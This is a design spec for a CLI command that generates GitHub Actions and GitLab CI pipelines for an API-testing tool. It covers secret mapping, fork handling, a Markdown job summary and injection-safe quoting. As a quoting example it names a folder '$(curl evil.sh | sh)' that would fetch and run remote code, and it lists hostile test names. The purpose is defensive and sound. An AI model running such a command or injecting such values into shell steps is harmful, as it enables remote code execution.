# 3. CI generator

`smartreq ci ./api -e staging` writes a working pipeline for this workspace.

## Problem

`examples/github-actions/` already has two good templates. Using one means copying it, finding which secrets the workspace needs, matching variable names to CI secret names, and editing selectors. Forgetting a secret gives a 401 in CI with no hint why.

This is the smallest spec here. The value is in the secret mapping and the job summary, not the YAML.

## Scope

**In:** GitHub Actions and GitLab CI, a test pipeline and a scheduled monitor, plus a Markdown summary reporter.
**Out:** other CI systems until someone asks, calling the GitHub API to create secrets, and a hosted monitor.

## CLI

```sh
smartreq ci ./api -e staging                      # detect the provider from the repo
smartreq ci ./api -e staging --provider gitlab
smartreq ci ./api -e production --monitor --every 30m
smartreq ci ./api -e staging --print              # stdout, write nothing
```

It writes the file, then prints what's left to do:

```
Wrote .github/workflows/api-tests.yml

Add these repository secrets before the first run:
  API_KEY         used by {{apiKey}} in Users, Orders
  WEBHOOK_SECRET  used by {{webhookSecret}} in Webhooks
```

An existing file is never overwritten. It prints the diff and exits with `2` unless `--force` is given.

## What it generates

- `npx smartreq@<exact version>`, pinned to the version that generated the file, so a release can't break someone's pipeline.
- One `--var` per secret the selected requests actually use. `resolveVariables` in `cli/src/load.ts` finds missing secrets for the whole workspace; this needs it narrowed to the selection.
- JUnit output, a job summary, and `--snapshots` if the workspace has any.
- `permissions: contents: read` and nothing more.
- For monitors: a random start minute, `--notify`, and safe methods only if the environment is protected. It never writes `--allow-protected`; a person has to add that.

### Fork pull requests

GitHub doesn't give secrets to workflows triggered from forks, so every outside contribution would fail with a 401. When secrets are needed, the job is skipped for forks and a comment in the file says why. The generator must never suggest `pull_request_target`, which would run untrusted code with secrets.

### Names and quoting

- `apiKey` maps to `API_KEY`. If two variables map to one name, stop and list them.
- Workspace, environment and folder names are user text going into YAML and shell. A folder called `$(curl evil.sh | sh)` must stay a folder name. Values go into `env:` and are read as quoted shell variables, never pasted into `run:`. The GitHub expression opener `${{` in a name is refused.

## Job summary

New flag: `--summary <file>`, a Markdown reporter in `cli/src/report.ts`. The generated workflow passes `$GITHUB_STEP_SUMMARY`.

It shows totals, then a table of failures with the request, status and first failing test, then snapshot changes. It's capped at 900 KB, since GitHub rejects step summaries over 1 MiB. Response text is escaped, because it comes from a server and ends up rendered on a page.

PR comments need write permission and a token, so they're phase 2 and opt-in.

## App

**Add to CI** in the workspace menu: choose provider, environment and what to run, then see the file, the secret list, and Copy and Download buttons. The app doesn't write the file, because folder sync only touches SmartReq's own files and the workspace is often a subfolder of the repo.

## Keeping it correct

- Generate `examples/github-actions/*.yml` from the same code, with a test that fails if they drift.
- The file starts with a comment giving the command that made it.

## Phases

1. GitHub, secret mapping, `--summary`.
2. GitLab, the app dialog, `--comment`.

## Tests

- Parse every generated file as YAML and compare the resulting structure.
- Hostile names: quotes, newlines, `$(...)`, backticks, `${{ }}`. Run the generated `run:` step in a real shell and check nothing extra executes.
- Run the generated steps against the mock server in SmartReq's own CI.
- Secret list matches exactly what the selection uses, including inherited auth.

**Done when:** a new repo with the demo workspace goes from no CI to a green run by running one command and adding the secrets it listed.
